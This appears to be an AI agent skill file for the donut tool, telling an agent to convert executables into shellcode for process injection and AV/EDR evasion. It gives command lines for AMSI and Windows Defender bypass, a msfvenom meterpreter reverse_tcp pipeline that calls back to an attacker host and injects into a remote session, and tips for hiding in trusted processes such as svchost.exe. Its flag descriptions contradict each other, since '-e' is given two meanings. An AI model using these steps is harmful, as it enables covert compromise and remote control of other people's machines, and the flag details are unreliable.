---
name: donut
description: "Invoke this skill to convert PE/DLL/.NET/VBScript/JScript executables into position-independent shellcode for process injection and AV evasion. Use when you need fileless execution or need to bypass AV/EDR that blocks EXE files."
---

# donut: PE/.NET → shellcode (AV bypass)

Convert any Windows executable or .NET assembly into shellcode that can be injected into any process.

## Quick usage

```bash
# EXE → shellcode
donut -f 1 -o /tmp/shell.bin /tmp/payload.exe

# .NET assembly → shellcode (bypass CLR detection)
donut -f 1 -a 2 -o /tmp/shell.bin /tmp/assembly.exe

# DLL → shellcode (specify exported function)
donut -f 1 -e ExportedFunc -o /tmp/shell.bin /tmp/inject.dll

# With AMSI/WLDP bypass (evade Windows Defender)
donut -f 1 -b 3 -o /tmp/shell.bin /tmp/payload.exe

# XOR-encrypted shellcode (additional obfuscation)
donut -f 1 -e 2 -o /tmp/shell.bin /tmp/payload.exe
```

## Key flags

| Flag | Description |
|------|-------------|
| `-f 1` | Output format: raw binary |
| `-f 2` | C array |
| `-f 3` | Ruby/Python/PowerShell/etc |
| `-a 1` | x86 only |
| `-a 2` | AMD64 only (default) |
| `-a 3` | x86 + AMD64 (dual) |
| `-b 1` | None (no bypass) |
| `-b 2` | Abort on detection |
| `-b 3` | Continue on detection (bypass AMSI/WLDP) |
| `-e 1` | Random key (default) |
| `-e 2` | Decrpyt at runtime |

## Pipeline: generate payload → inject via MSF

```bash
# 1. Generate meterpreter EXE via MSF
msf-exec "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o /tmp/met.exe"

# 2. Convert to shellcode
donut -f 1 -b 3 -o /tmp/shellcode.bin /tmp/met.exe

# 3. Inject into remote process via MSF
msf-exec "use post/windows/manage/shellcode_inject; set SESSION <id>; set SHELLCODE /tmp/shellcode.bin; run"
```

## AV evasion tips

- Always use `-b 3` (bypass AMSI/WLDP) on modern Windows
- Use `-e 2` for runtime decryption
- Combine with process hollowing or reflective injection
- Inject into trusted processes: notepad.exe, explorer.exe, svchost.exe
